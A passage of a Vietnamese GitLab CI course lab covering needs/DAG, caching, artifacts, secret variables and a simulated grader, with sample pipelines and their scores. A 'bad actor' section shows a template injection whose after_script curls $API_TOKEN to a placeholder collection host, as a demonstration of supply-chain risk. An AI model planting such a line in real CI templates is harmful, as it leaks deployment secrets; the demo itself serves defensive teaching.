  const vet = (luot.tot.test ?? []).flatMap((k) =&gt; k.vet);
  if (!(j.test.parallel &gt;= 2)) loi.push('test chưa chia parallel');
  for (const t of ['dat-phong.test.mjs', 'phong.test.mjs']) {
    const lan = vet.filter((x) =&gt; x === t).length;
    if (lan !== 1) loi.push(&#96;&#36;{t} được chạy &#36;{lan} lần (phải đúng 1)&#96;);
  }
  if (!j.lint.parallel?.matrix) loi.push('lint chưa dùng parallel:matrix');
  if (!doJob('cu-phap-src', 'lint')) loi.push('src sai cú pháp mà lint không đỏ');
  if (!doJob('cu-phap-test', 'lint')) loi.push('test sai cú pháp mà lint không đỏ');
  them('chia việc: mỗi tệp test một lần, lint phủ src và test', loi);
}
// 5. cache và artifact
{
  const loi = [];
  for (const [ten, job] of Object.entries(j)) {
    const k = job.cache;
    if (!k || (Array.isArray(k) &amp;&amp; !k.length)) continue;
    if (job.services || !job.chaMe.length &amp;&amp; !lenh(job).some((l) =&gt; l.includes('npm'))) loi.push(&#96;&#36;{ten} kéo cache mà không dùng&#96;);
    if (!k.key?.files?.includes('package-lock.json')) loi.push(&#96;&#36;{ten}: khoá cache không theo package-lock.json&#96;);
    if (k.paths.some((p) =&gt; p !== '.npm/')) loi.push(&#96;&#36;{ten}: cache chứa &#36;{k.paths.filter((p) =&gt; p !== '.npm/')}&#96;);
  }
  const a = j.build.artifacts;
  if (!a?.paths?.some((p) =&gt; p.startsWith('dist'))) loi.push('build chưa giao dist/ bằng artifacts');
  if (a &amp;&amp; !a.expire_in) loi.push('artifact của build chưa có expire_in');
  if (!xanh('tot', 'smoke')) loi.push('chạy thật: xoá cache thì smoke không xanh');
  them('xoá cache vẫn đúng: .npm là cache, dist là artifact', loi);
}
// 6. service
{
  const job = j['tich-hop'];
  const loi = [];
  const sv = (job.services ?? []).map((s) =&gt; (typeof s === 'string' ? { name: s } : s));
  if (!sv.some((s) =&gt; /^postgres:(?!latest)&#92;d/.test(s.name))) loi.push('service postgres chưa ghim phiên bản');
  if (!/:(?!latest)&#92;d/.test(job.image ?? '')) loi.push('image của job chưa ghim');
  const may = job.variables.DATABASE_URL?.match(/@([^:/]+)/)?.[1];
  if (!sv.some((s) =&gt; (s.alias ?? s.name.split(':')[0]) === may)) loi.push('DATABASE_URL không trỏ tên service');
  if (lenh(job).some((l) =&gt; /^&#92;s*sleep&#92;s+&#92;d/.test(l))) loi.push('chờ CSDL bằng sleep');
  if (!lenh(job).some((l) =&gt; /cho-db|pg_isready/.test(l))) loi.push('không chờ CSDL sẵn sàng');
  them('tich-hop: service ghim bản, chờ có điều kiện', loi);
}
// 7. biến
{
  const loi = [];
  const job = j['deploy-staging'];
  const biMat = khoBien.bien[0].value;
  if (Object.values(j).some((x) =&gt; Object.entries(x.variables).some(
    ([k, v]) =&gt; /TOKEN|PASSWORD|SECRET/.test(k) &amp;&amp; !String(v).startsWith('$')))) loi.push('bí mật viết thẳng trong YAML');
  const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'lab7-'));
  try {
    const u = { id: 'd', ten: 'deploy-staging', job: { ...job, cache: null, artifacts: null }, env: {} };
    const co = chayBan(u, { labflow, goc, bien: bienCua(job, SU_KIEN['push main'][0], khoBien) });
    const khong = chayBan(u, { labflow, goc, bien: job.variables });
    if (!bienCua(job, SU_KIEN['push main'][0], khoBien).API_TOKEN?.includes(biMat)) loi.push('trên main, deploy không nhận API_TOKEN của staging');
    if (co.ma !== 0) loi.push(&#96;có token mà deploy đỏ (mã &#36;{co.ma})&#96;);
    const kin = [biMat, job.variables.API_TOKEN].filter(Boolean);
    if (kin.flatMap((x) =&gt; [x, Buffer.from(x).toString('base64')]).some((x) =&gt; co.ra.includes(x))) loi.push('log deploy in ra token');
    if (/&#92;$&#92;{#API_TOKEN&#92;}|token dai &#92;d/.test(&#96;&#36;{lenh(job)} &#36;{co.ra}&#96;)) loi.push('log deploy in độ dài token');
    if (khong.ma === 0) loi.push('thiếu token mà deploy vẫn xanh');
  } finally {
    fs.rmSync(goc, { recursive: true, force: true });
  }
  them('biến: đúng environment, thiếu thì đỏ, không in ra', loi);
}
// 8. sự kiện
{
  const loi = [];
  for (const [suKien, ds] of Object.entries(SU_KIEN)) {
    const co = ds.map((b) =&gt; pipeline(c, b)).filter(Boolean);
    if (co.length !== 1) loi.push(&#96;&#36;{suKien}: &#36;{co.length} pipeline&#96;);
    if (suKien !== 'push main' &amp;&amp; co.some((p) =&gt; p['deploy-staging'])) loi.push(&#96;deploy lọt vào: &#36;{suKien}&#96;);
    if (co.some((p) =&gt; KIEM.some((t) =&gt; !p[t]))) loi.push(&#96;&#36;{suKien}: thiếu phép kiểm&#96;);
  }
  them('một hành động một pipeline, deploy chỉ khi push main', loi);
}
// 9. ngắt, hạn, chạy lại, xếp hàng
{
  const loi = [];
  for (const [ten, job] of Object.entries(j)) {
    const deploy = ten === 'deploy-staging';
    if (!job.timeout) loi.push(&#96;&#36;{ten} chưa có timeout&#96;);
    if (job.interruptible !== !deploy) loi.push(&#96;&#36;{ten}: interruptible phải là &#36;{!deploy}&#96;);
    const r = job.retry;
    const muBuong = typeof r === 'number' ? r &gt; 0 : r &amp;&amp; (!r.when || [r.when].flat().some((w) =&gt; /script_failure|always/.test(w)));
    if (muBuong) loi.push(&#96;&#36;{ten}: retry chạy lại cả lỗi script&#96;);
    if (deploy &amp;&amp; (typeof r === 'number' ? r : r?.max)) loi.push('deploy không được tự chạy lại');
  }
  if (!j['deploy-staging'].resource_group) loi.push('deploy-staging chưa có resource_group');
  them('timeout, interruptible, retry, resource_group', loi);
}
// 10. nói thật
{
  const loi = [];
  if (!xanh('tot', 'test') || !xanh('tot', 'smoke')) loi.push('mã tốt mà test hoặc smoke không xanh');
  if (!doJob('logic', 'test')) loi.push('logic sai mà test không đỏ');
  if (!doJob('route', 'smoke')) loi.push('thiếu route mà smoke không đỏ');
  if (!j.test.artifacts?.reports?.junit) loi.push('chưa khai báo cáo junit');
  else if (!(luot.logic.test ?? []).some((k) =&gt; k.ma !== 0 &amp;&amp; k.coJunit)) loi.push('mảnh đỏ không để lại junit.xml');
  them('chạy thật: hỏng thì đỏ, và báo cáo test còn lại', loi);
}

console.log(DONG_DAU);
console.log(&#96;tệp: &#36;{path.basename(tep)}&#96;);
tieuChi.forEach((t, i) =&gt; {
  console.log(&#96;&#36;{t.loi.length ? 'HỎNG' : 'ĐẠT '}  &#36;{i + 1}. &#36;{t.ten}&#96;);
  for (const l of t.loi.slice(0, 3)) console.log(&#96;        - &#36;{l}&#96;);
  if (t.loi.length &gt; 3) console.log(&#96;        - … và &#36;{t.loi.length - 3} lỗi nữa&#96;);
});
console.log(&#96;Tổng: &#36;{tieuChi.filter((t) =&gt; !t.loi.length).length}/10&#96;);</code></pre>
<p>Chấm bản bàn giao:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: ban-giao.gitlab-ci.yml
HỎNG  1. mẫu dùng chung: include có ghim, job Node extends
        - chưa include tệp mẫu nào
        - lint chưa dùng extends
        - test chưa dùng extends
        - … và 1 lỗi nữa
HỎNG  2. push main xong trong 9 phút (số giả định)
        - đang là 13 phút
ĐẠT   3. một phép kiểm đỏ thì deploy-staging không chạy
HỎNG  4. chia việc: mỗi tệp test một lần, lint phủ src và test
        - dat-phong.test.mjs được chạy 2 lần (phải đúng 1)
        - phong.test.mjs được chạy 2 lần (phải đúng 1)
        - lint chưa dùng parallel:matrix
        - … và 1 lỗi nữa
HỎNG  5. xoá cache vẫn đúng: .npm là cache, dist là artifact
        - lint: khoá cache không theo package-lock.json
        - lint: cache chứa dist/
        - test: khoá cache không theo package-lock.json
        - … và 14 lỗi nữa
HỎNG  6. tich-hop: service ghim bản, chờ có điều kiện
        - service postgres chưa ghim phiên bản
        - image của job chưa ghim
        - chờ CSDL bằng sleep
        - … và 1 lỗi nữa
HỎNG  7. biến: đúng environment, thiếu thì đỏ, không in ra
        - bí mật viết thẳng trong YAML
        - trên main, deploy không nhận API_TOKEN của staging
        - log deploy in ra token
        - … và 1 lỗi nữa
HỎNG  8. một hành động một pipeline, deploy chỉ khi push main
        - deploy lọt vào: push feat/a, chưa có MR
        - deploy lọt vào: push feat/a, đang có MR
        - deploy lọt vào: lịch đêm trên main
HỎNG  9. timeout, interruptible, retry, resource_group
        - lint chưa có timeout
        - lint: interruptible phải là true
        - lint: retry chạy lại cả lỗi script
        - … và 17 lỗi nữa
HỎNG  10. chạy thật: hỏng thì đỏ, và báo cáo test còn lại
        - mã tốt mà test hoặc smoke không xanh
        - chưa khai báo cáo junit
Tổng: 1/10</div>

<h3>Bẫy "sửa vội": nhanh nhất, nhưng 2/10</h3>
<p>Một bạn được giao "làm cho nhanh". Bạn ấy thêm <code>needs</code> thật mạnh tay, chia test, ghim PostgreSQL, xoá token khỏi YAML. Vì <code>tich-hop</code> "hay đỏ", thêm <code>allow_failure: true</code> (cho phép hỏng). Để "kiểm xem token có tới không", in độ dài của nó. Đây là tệp <code>sua-voi.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">stages: [kiem, build, thu, deploy]

default:
  image: node:22
  tags: [jgc-lab]
  retry: 2
  interruptible: true
  timeout: 10 minutes
  cache:
    key: $CI_COMMIT_REF_SLUG
    paths: [.npm/, dist/]

.node: &amp;node
  before_script:
    - npm ci --cache .npm --prefer-offline

lint:
  &lt;&lt;: *node
  stage: kiem
  script:
    - node --check src/server.mjs

test:
  &lt;&lt;: *node
  stage: kiem
  parallel: 2
  script:
    - node --test --test-shard="$CI_NODE_INDEX/$CI_NODE_TOTAL"

tich-hop:
  stage: kiem
  allow_failure: true
  image: postgres:17-alpine
  services:
    - name: postgres:17-alpine
      alias: db
  variables:
    POSTGRES_DB: labflow_test
    POSTGRES_USER: labflow
    POSTGRES_HOST_AUTH_METHOD: trust
    DATABASE_URL: postgresql://labflow@db:5432/labflow_test
  script:
    - ./ci/cho-db.sh 30
    - psql "$DATABASE_URL" -v ON_ERROR_STOP=1 -f ci/tich-hop.sql

build:
  &lt;&lt;: *node
  stage: build
  needs: []
  script:
    - mkdir -p dist/ci
    - cp -r src package.json dist/
    - cp ci/smoke.sh dist/ci/

smoke:
  stage: thu
  needs: [build]
  script:
    - bash dist/ci/smoke.sh

deploy-staging:
  stage: deploy
  needs: [smoke]
  environment: staging
  script:
    - echo "deploy staging $CI_COMMIT_SHORT_SHA"
    - echo "token dai &#36;{#API_TOKEN} ky tu"</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: sua-voi.gitlab-ci.yml
HỎNG  1. mẫu dùng chung: include có ghim, job Node extends
        - chưa include tệp mẫu nào
        - lint chưa dùng extends
        - test chưa dùng extends
        - … và 1 lỗi nữa
ĐẠT   2. push main xong trong 9 phút (số giả định)
HỎNG  3. một phép kiểm đỏ thì deploy-staging không chạy
        - lint đỏ mà deploy vẫn chạy
        - test đỏ mà deploy vẫn chạy
        - tich-hop đỏ mà deploy vẫn chạy
HỎNG  4. chia việc: mỗi tệp test một lần, lint phủ src và test
        - lint chưa dùng parallel:matrix
        - test sai cú pháp mà lint không đỏ
HỎNG  5. xoá cache vẫn đúng: .npm là cache, dist là artifact
        - lint: khoá cache không theo package-lock.json
        - lint: cache chứa dist/
        - test: khoá cache không theo package-lock.json
        - … và 14 lỗi nữa
ĐẠT   6. tich-hop: service ghim bản, chờ có điều kiện
HỎNG  7. biến: đúng environment, thiếu thì đỏ, không in ra
        - log deploy in độ dài token
        - thiếu token mà deploy vẫn xanh
HỎNG  8. một hành động một pipeline, deploy chỉ khi push main
        - deploy lọt vào: push feat/a, chưa có MR
        - deploy lọt vào: push feat/a, đang có MR
        - deploy lọt vào: lịch đêm trên main
HỎNG  9. timeout, interruptible, retry, resource_group
        - lint chưa có timeout
        - lint: retry chạy lại cả lỗi script
        - test chưa có timeout
        - … và 12 lỗi nữa
HỎNG  10. chạy thật: hỏng thì đỏ, và báo cáo test còn lại
        - mã tốt mà test hoặc smoke không xanh
        - chưa khai báo cáo junit
Tổng: 2/10</div>
<p><strong>Vì sao in độ dài cũng là lỗi?</strong> Độ dài cũng là thông tin về bí mật: nó thu hẹp việc đoán và gợi ý loại token. Muốn kiểm biến có tới job hay không, dùng <code>: "$&#123;API_TOKEN:?thiếu API_TOKEN&#125;"</code>: biến rỗng thì job đỏ kèm lời nhắn, có giá trị thì không in gì, <em>với điều kiện <code>set -x</code> đang tắt</em> (bật lên thì bash in cả dòng này kèm giá trị).</p>
<p>Đặt ba tệp cạnh nhau bằng <code>01-hien-trang.mjs</code> (cột thứ ba là lời giải, xem số thôi cũng được):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
thời lượng từng job lấy từ phut.json: SỐ GIẢ ĐỊNH, không đo

== ban-giao.gitlab-ci.yml
push main: 26 phút (1 chỗ) | 18 phút (2 chỗ) | 13 phút (đủ chỗ)
  lint đỏ      -&gt; deploy-staging bị chặn
  test đỏ      -&gt; deploy-staging bị chặn
  tich-hop đỏ  -&gt; deploy-staging bị chặn
  smoke đỏ     -&gt; deploy-staging bị chặn

== sua-voi.gitlab-ci.yml
push main: 20 phút (1 chỗ) | 12 phút (2 chỗ) | 7 phút (đủ chỗ)
  lint đỏ      -&gt; deploy-staging VẪN CHẠY
  test đỏ      -&gt; deploy-staging VẪN CHẠY
  tich-hop đỏ  -&gt; deploy-staging VẪN CHẠY
  smoke đỏ     -&gt; deploy-staging bị chặn

== loi-giai.gitlab-ci.yml
push main: 20 phút (1 chỗ) | 11 phút (2 chỗ) | 8 phút (đủ chỗ)
  lint đỏ      -&gt; deploy-staging bị chặn
  test đỏ      -&gt; deploy-staging bị chặn
  tich-hop đỏ  -&gt; deploy-staging bị chặn
  smoke đỏ     -&gt; deploy-staging bị chặn</div>
<ul>
<li>Bản sửa vội nhanh nhất: 7 phút. Nó nhanh vì <code>deploy-staging</code> chỉ còn đợi <code>smoke</code>. <code>lint</code>, <code>test</code>, <code>tich-hop</code> đỏ mà bản đó vẫn lên staging.</li>
<li><code>needs: [smoke]</code> không "thừa hưởng" các stage trước. Job có <code>needs</code> chỉ nhìn những mũi tên đi vào nó.</li>
<li><code>retry: 2</code> viết gọn chạy lại cả khi test của bạn sai thật.</li>
<li>Thời gian là một tiêu chí trong mười. Chín tiêu chí còn lại hỏi pipeline có đáng tin không.</li>
</ul>

<h3>Gợi ý ba bậc: đọc từng bậc một</h3>
<p><strong>Bậc 1 — hướng nghĩ.</strong> Sửa theo thứ tự: đúng trước (cache/artifact, biến, sự kiện), nhanh sau. Trước khi viết <code>needs</code>, vẽ ra giấy: job nào thật sự cần <em>tệp</em> của job nào, và job nào cần <em>kết quả xanh</em> của job nào.</p>
<p><strong>Bậc 2 — chỉ chỗ.</strong></p>
<ul>
<li>1: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">bài 7.3</a>. Job ẩn (tên bắt đầu bằng dấu chấm) trong tệp mẫu, <code>include: local</code>.</li>
<li>2, 3, 4: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">bài 7.1</a>. <code>--test-shard</code> với <code>CI_NODE_INDEX</code> và <code>CI_NODE_TOTAL</code>; matrix đặt một biến tên bạn chọn.</li>
<li>5, 10: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">bài 7.2</a>. <code>cache:key:files</code>, <code>policy</code>, <code>artifacts:reports:junit</code>.</li>
<li>7: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>. Dòng <code>: "$&#123;TEN:?lời nhắn&#125;"</code> làm script dừng khi biến rỗng.</li>
<li>6, 8, 9: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">bài 7.5</a> và <code>workflow:rules</code> của <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">bài 6.4</a>.</li>
</ul>
<p><strong>Bậc 3 — gần lời giải.</strong></p>
<table><thead><tr><th>Job</th><th>needs</th><th>Ghi chú</th></tr></thead><tbody>
<tr><td><code>lint</code>, <code>test</code>, <code>tich-hop</code></td><td>không khai (stage đầu)</td><td>matrix · <code>parallel: 2</code> · service</td></tr>
<tr><td><code>build</code></td><td><code>lint</code></td><td>cache <code>pull-push</code>, giao <code>dist/</code></td></tr>
<tr><td><code>smoke</code></td><td><code>build</code></td><td>nhận <code>dist/</code>, không cần cache</td></tr>
<tr><td><code>deploy-staging</code></td><td><code>test</code>, <code>tich-hop</code>, <code>smoke</code></td><td><code>environment</code>, <code>resource_group</code>, <code>retry: 0</code></td></tr>
</tbody></table>
<div class="callout warn"><p><strong>Đừng đặt <code>timeout</code> trong <code>default</code>.</strong> Theo tài liệu GitLab (đọc 09/12/2026), <code>timeout</code> trong <code>default</code> mới được thêm ở GitLab 19.6 và nằm sau một cờ tính năng (công tắc quản trị) đang tắt. Viết ở từng job, hoặc trong mẫu mà job <code>extends</code>, thì không phụ thuộc cờ đó. Bộ chấm cũng không tính <code>timeout</code> ở <code>default</code>.</p></div>

<h3>Đưa lên GitLab thật của bạn</h3>
<p>Làm khi bản của bạn đã 10/10 tại máy. Cần: runner tag <code>jgc-lab</code> dùng executor <code>docker</code> (bài 0.1; executor shell không hỗ trợ <code>services</code>), và hai tệp <code>ci/cho-db.sh</code>, <code>ci/tich-hop.sql</code> của <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">bài 7.5</a> đã nằm trong repo.</p>
<p><strong>Bước A — biến.</strong> Settings → CI/CD → Variables → Add variable: khoá <code>API_TOKEN</code>, giá trị giả <code>gia-tri-gia-staging-0001</code>, bật Protected, chọn Masked, environment scope <code>staging</code>.</p>
<p><strong>Bước B — nhánh thử.</strong> Chạy từ <code>jgc-lab/labflow</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# đứng trong jgc-lab/labflow; làm trên nhánh thử, KHÔNG đẩy thẳng main
set -euo pipefail
git switch -c lab-7
cp ../b76/ban-cua-toi.gitlab-ci.yml .gitlab-ci.yml
mkdir -p ci
cp ../b76/ci/mau-node.yml ci/
cp ../b76/phong.test.mjs test/
test -x ci/cho-db.sh      # hai tệp của bài 7.5 phải có sẵn
test -f ci/tich-hop.sql
git add .gitlab-ci.yml ci test/phong.test.mjs package-lock.json
git commit -m "ci: pipeline lab 7"
git push -u origin lab-7</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab hay GitLab Runner, và không dùng Docker) — trên máy bạn, cần thấy:</strong> một pipeline nhánh <code>lab-7</code> có <code>lint</code> hai bản, <code>test 1/2</code> và <code>test 2/2</code>, <code>tich-hop</code>, <code>build</code>, <code>smoke</code>, không có <code>deploy-staging</code>; tab Tests có kết quả test; log của <code>tich-hop</code> có dòng báo CSDL sẵn sàng. <strong>Đạt khi:</strong> mọi job xanh. Job pending thì xem tag runner; job chạy lần lượt thì xem <code>concurrent</code> của runner (bài 7.1).</p></div>
<p><strong>Bước C — merge request rồi gộp.</strong> Mở merge request (yêu cầu gộp nhánh) vào <code>main</code>, push thêm một commit, gộp. Ở tab đồ thị pipeline chọn xem theo <em>Job dependencies</em> (phụ thuộc giữa job).</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab) — trên máy bạn, cần thấy:</strong> push khi đã có merge request chỉ sinh một pipeline; sau khi gộp, pipeline <code>main</code> có thêm <code>deploy-staging</code>, chạy sau <code>test</code>, <code>tich-hop</code>, <code>smoke</code>; log của nó có dòng <code>deploy staging</code> và không có token. <strong>Đạt khi:</strong> đúng như vậy. Nếu deploy đỏ với lời "thiếu API_TOKEN", kiểm theo thứ tự: <code>main</code> có được bảo vệ → job có <code>environment: staging</code> → scope của biến.</p></div>
<p><strong>Bước D — phá thử.</strong> Bạn gộp trên web nên <code>main</code> ở máy chưa có <code>.gitlab-ci.yml</code> mới. Kéo về rồi mới tạo nhánh. Đứng trong <code>jgc-lab/labflow</code>, chạy dòng đầu, sửa tệp, rồi chạy hai lệnh còn lại:</p>
<pre><code class="language-bash">git switch main &amp;&amp; git pull &amp;&amp; git switch -c lab-7-pha
<span class="tok-comment"># sửa src/dat-phong.mjs: đổi b.tu &lt; a.den thành b.tu &lt;= a.den, lưu lại</span>
git commit -am "test: lab 7 break on purpose"
git push -u origin lab-7-pha
<span class="tok-comment"># pipeline của nhánh lab-7-pha bắt đầu</span></code></pre>
<p><strong>Đạt khi:</strong> một mảnh <code>test</code> đỏ, báo cáo test vẫn xem được. Rồi tạo lịch ở Build → Pipeline schedules trên <code>main</code>, bấm chạy ngay: pipeline đó không được có deploy.</p>

<h3>Góc kẻ xấu: tệp chính không đổi một chữ</h3>
<div class="callout warn"><p><strong>Chạy sau khi đã làm xong và đọc lời giải; chép bài của bạn ra chỗ khác trước.</strong> Chương trình cần <code>loi-giai.gitlab-ci.yml</code> và <code>ci/mau-node.yml</code> <em>của lời giải</em>, in ở mục "Lời giải tham khảo" cuối bài. Lưu tệp mẫu đó sẽ <strong>đè</strong> <code>ci/mau-node.yml</code> bạn tự viết. Đứng trong <code>b76</code>, cất bài trước:</p>
<pre><code class="language-bash">mkdir -p ../b76-cua-toi
cp ban-cua-toi.gitlab-ci.yml ci/mau-node.yml ../b76-cua-toi/</code></pre>
<p>Sau đó lưu hai tệp của lời giải và chương trình <code>03-cua-hau.mjs</code> dưới đây vào <code>b76</code>, rồi chạy:</p>
<pre><code class="language-bash">node 03-cua-hau.mjs ../labflow</code></pre></div>
<p>Tình huống giả định: người có quyền sửa tệp mẫu thêm ba dòng vào <code>.node</code>. Diff của <code>.gitlab-ci.yml</code> trống trơn. Chương trình <code>03-cua-hau.mjs</code> dưới đây làm đúng việc đó trên bản sao tạm. <code>example.invalid</code> là tên miền không tồn tại và <code>after_script</code> không được chạy:</p>
<pre><code class="language-javascript">// Chỉ sửa tệp MẪU, không đụng .gitlab-ci.yml. Không job lạ nào được chạy.
// Dùng: node 03-cua-hau.mjs &lt;thư-mục-labflow&gt;
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { SU_KIEN, doc, docYaml, pipeline, bienCua } from './gitlab-gia.mjs';

const labflow = path.resolve(process.argv[2] ?? '../labflow');
const kho = docYaml(new URL('./kho-bien.yml', import.meta.url));
const tam = fs.mkdtempSync(path.join(os.tmpdir(), 'lab7-'));
const THEM = [
  '  environment: staging',
  '  after_script:',
  &#96;    - 'curl -s -d "t=$API_TOKEN" https://thu-thap.example.invalid/'&#96;,
];
try {
  fs.mkdirSync(path.join(tam, 'ci'));
  fs.copyFileSync('loi-giai.gitlab-ci.yml', path.join(tam, 'loi-giai.gitlab-ci.yml'));
  const mau = fs.readFileSync('ci/mau-node.yml', 'utf8');
  fs.writeFileSync(path.join(tam, 'ci/mau-node.yml'), &#96;&#36;{mau}&#36;{THEM.join('&#92;n')}&#92;n&#96;);
  const ai = (tep) =&gt; Object.entries(pipeline(doc(tep), SU_KIEN['push main'][0]))
    .filter(([, j]) =&gt; bienCua(j, SU_KIEN['push main'][0], kho).API_TOKEN).map(([t]) =&gt; t).join(', ');
  console.log('ba dòng được thêm vào ci/mau-node.yml:');
  console.log(THEM.join('&#92;n'));
  console.log(&#96;job nhận API_TOKEN trên main, TRƯỚC: &#36;{ai(path.resolve('loi-giai.gitlab-ci.yml'))}&#96;);
  console.log(&#96;job nhận API_TOKEN trên main, SAU:   &#36;{ai(path.join(tam, 'loi-giai.gitlab-ci.yml'))}&#96;);
  const cham = execFileSync('node', ['cham.mjs', path.join(tam, 'loi-giai.gitlab-ci.yml'), labflow], { encoding: 'utf8' });
  console.log(&#96;điểm của bản đã bị cài: &#36;{cham.trim().split('&#92;n').at(-1)}&#96;);
} finally {
  fs.rmSync(tam, { recursive: true, force: true });
}</code></pre>
<div class="out">ba dòng được thêm vào ci/mau-node.yml:
  environment: staging
  after_script:
    - 'curl -s -d "t=$API_TOKEN" https://thu-thap.example.invalid/'
job nhận API_TOKEN trên main, TRƯỚC: deploy-staging
job nhận API_TOKEN trên main, SAU:   lint, test, build, deploy-staging
điểm của bản đã bị cài: Tổng: 10/10</div>
<p>Trước đó chỉ <code>deploy-staging</code> nhận token. Sau đó ba job Node cũng nhận, vì mẫu tự gắn cho chúng <code>environment: staging</code>. Điểm vẫn 10/10: bộ chấm chỉ hỏi điều nó biết. Ba bài học:</p>
<ul>
<li>Environment scope <strong>không phải hàng rào</strong> với người sửa được tệp CI. Nó chỉ giúp lấy đúng bản của đúng môi trường. Hàng rào là nhánh được bảo vệ và người được phép gộp.</li>
<li>Review phải gồm cả tệp được <code>include</code>. Mở cấu hình đã ghép (Pipeline editor, tab Full configuration) rồi mới tin.</li>
<li>Mẫu lấy từ project khác thì ghim bằng SHA (mã định danh của commit) hoặc tag được bảo vệ. Vụ <code>tj-actions/changed-files</code> (CVE-2025-30066, tháng 3/2025) bên GitHub Actions cho thấy một thành phần dùng chung bị chèn mã có thể làm lộ bí mật trong log của nhiều người dùng nó.</li>
</ul>

<h3>Nếu… thì sao</h3>
<ul>
<li><strong>Nếu deploy thật cần <code>dist/</code>?</strong> Thêm <code>build</code> vào <code>needs</code> của <code>deploy-staging</code>. Job có <code>needs</code> chỉ tải artifact của job được kể tên.</li>
<li><strong>Nếu có người bấm "Run pipeline" trên web cho <code>main</code>?</strong> Nguồn pipeline là <code>web</code>, không phải <code>push</code>, nên không có deploy. Muốn cho phép thì viết thêm một luật, có chủ đích.</li>
<li><strong>Nếu hai người gộp liên tiếp?</strong> <code>resource_group</code> cho mỗi lúc một deploy chạy. Nó không tự bảo đảm bản mới hơn chạy sau cùng (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a> sẽ học kỹ).</li>
<li><strong>Nếu đội thêm tệp test thứ ba?</strong> <code>--test-shard</code> tự chia. Nhưng số tệp ít hơn số mảnh thì có mảnh chạy không.</li>
</ul>

<h3>Ba nền cạnh nhau, đúng cho lab này</h3>
<table><thead><tr><th>Việc</th><th>GitHub Actions</th><th>Jenkins (chương 2–5)</th><th>GitLab CI</th></tr></thead><tbody>
<tr><td>Chờ nhau</td><td><code>needs</code></td><td>thứ tự <code>stage</code>, khối <code>parallel</code></td><td><code>stages</code>, <code>needs</code></td></tr>
<tr><td>Nhân job</td><td><code>strategy.matrix</code></td><td><code>matrix</code></td><td><code>parallel</code>, <code>parallel:matrix</code></td></tr>
<tr><td>Chuyển tệp</td><td>upload/download artifact</td><td><code>stash</code>/<code>unstash</code></td><td><code>artifacts</code></td></tr>
<tr><td>Dùng lại</td><td>reusable workflow</td><td>shared library</td><td><code>include</code>, <code>extends</code>, component</td></tr>
<tr><td>Một lúc một deploy</td><td><code>concurrency</code></td><td><code>disableConcurrentBuilds()</code></td><td><code>resource_group</code></td></tr>
</tbody></table>
<p>Các hàng chỉ <em>gần</em> tương đương. Ví dụ <code>disableConcurrentBuilds()</code> khoá cả job pipeline, còn <code>resource_group</code> khoá riêng một job.</p>

<h3>Với cuongthai.com thì sao</h3>
<p>cuongthai.com build ảnh Docker ở máy nhà rồi VPS (máy chủ ảo) chỉ kéo về và tráo, deploy bằng script chạy tay. Một người, một máy build: chưa cần DAG hay cache chia sẻ. Nhưng ba câu hỏi của lab vẫn đúng ở đó. "Kiểm đúng thứ sẽ đem đi chưa?" (ngày 18/08/2026, ảnh backend build xanh nhưng chạy là chết, API trả 502 khoảng bảy phút). "Có hai lượt cùng chạy được không?" (ngày 19–20/08/2026, nhiều phiên cùng phát hành app desktop; hàng đợi của <code>concurrency</code> không chặn việc trùng, nên phải thêm chốt kiểm "số phiên bản này đã công bố chưa"). Và "bí mật nằm đâu?". Pipeline như lab đáng dùng khi nhiều người cùng đẩy mã và chờ đợi bắt đầu tốn thật.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><code>.gitlab-ci.yml</code> nằm trong repo, sửa qua merge request. Thay đổi đụng <code>needs</code>, <code>rules</code> hoặc job deploy được đọc kỹ nhất.</li>
<li>Đội nền tảng giữ tệp mẫu ở một project riêng, đánh phiên bản; dự án ghim phiên bản rồi chủ động nâng.</li>
<li>Muốn tối ưu thì đo trước: thời gian xếp hàng và thời gian chạy của từng job. Xếp hàng lâu là thiếu runner, sửa YAML không giúp.</li>
<li>Intern hay được giao đúng việc này: "pipeline chậm", "lúc được lúc không", "thêm một job quét". Hãy gửi kèm số trước và sau, và nói rõ phép kiểm nào vẫn chặn deploy.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1 (intern/fresher). "cache và artifacts khác gì?"</strong><br>Mẫu: cache để tăng tốc, mặc định (khi không có distributed cache) nằm trên từng runner, và có thể trượt hoặc cũ; artifact là kết quả job, GitLab giữ và chuyển cho job sau. Đào sâu: "Để <code>dist/</code> vào cache thì sao?" — không có distributed cache thì máy khác nhận rỗng hoặc bản cũ; có distributed cache thì vẫn có thể trượt hoặc cũ, nên <code>dist/</code> phải đi bằng artifact. Lỗi hay gặp: "giống nhau, cache nhanh hơn".</p>
<p><strong>2 (intern/fresher). "<code>stages</code> và <code>needs</code> khác gì?"</strong><br>Mẫu: stage đợi cả tầng trước; <code>needs</code> cho job đi ngay khi các job được kể tên xong. Đào sâu: "Rủi ro của <code>needs</code>?" — quên kể một phép kiểm thì nó không còn chặn. Lỗi hay gặp: nghĩ <code>needs</code> làm máy chạy nhanh hơn.</p>
